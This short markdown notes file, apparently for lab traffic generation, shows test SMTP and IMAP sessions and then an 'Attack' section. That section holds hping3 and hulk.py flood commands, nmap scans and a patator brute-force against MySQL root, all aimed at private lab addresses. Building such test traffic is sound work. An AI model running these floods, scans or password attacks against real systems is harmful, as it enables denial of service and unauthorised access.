# Test

Some testing payload

## Mail

```shell
openssl s_client -nocommands -quiet -connect mail.project.com:25 -starttls smtp
EHLO dd
AUTH LOGIN
echo -n alice | base64
MAIL FROM: alice@project.com
RCPT TO: bob@project.com
DATA
Subject: Hello World
From: alice@project.com
To: bob@project.com

Hello World

.
QUIT


openssl s_client -nocommands -quiet -connect mail.project.com:143 -starttls imap
a LOGIN bob bob
a SELECT INBOX
a FETCH 1 BODY[HEADER]
```

## Attack

```shell
## DoS
python3 hulk.py
  192.168.0.2
  80

timeout 6 hping3 -S --flood -V 192.168.0.2 -p 80
timeout 6 hping3 -S --flood -V 192.168.0.3 -p 3306
timeout 6 hping3 -S --flood -V 192.168.0.4 -p 25
timeout 6 hping3 -S --flood -V 192.168.0.4 -p 143
timeout 6 hping3 --udp --flood -p 53 192.168.0.1


## Probe
nmap -sS -T4 -Pn 192.168.0.1
nmap -sS -T4 -Pn 192.168.0.2
nmap -sS -T4 -Pn 192.168.0.3
nmap -sS -T4 -Pn 192.168.0.4

nmap -sT -T4 -Pn 192.168.0.1
nmap -sT -T4 -Pn 192.168.0.2
nmap -sT -T4 -Pn 192.168.0.3
nmap -sT -T4 -Pn 192.168.0.4

nmap -sU -T4 -Pn --top-ports 50 192.168.0.1
nmap -sU -T4 -Pn --top-ports 50 192.168.0.2
nmap -sU -T4 -Pn --top-ports 50 192.168.0.3
nmap -sU -T4 -Pn --top-ports 50 192.168.0.4


## Brute Force
patator mysql_login user=root password=FILE0 0=/root/wordlist.txt host=192.168.0.3 -x ignore:fgrep='Access denied for user'
```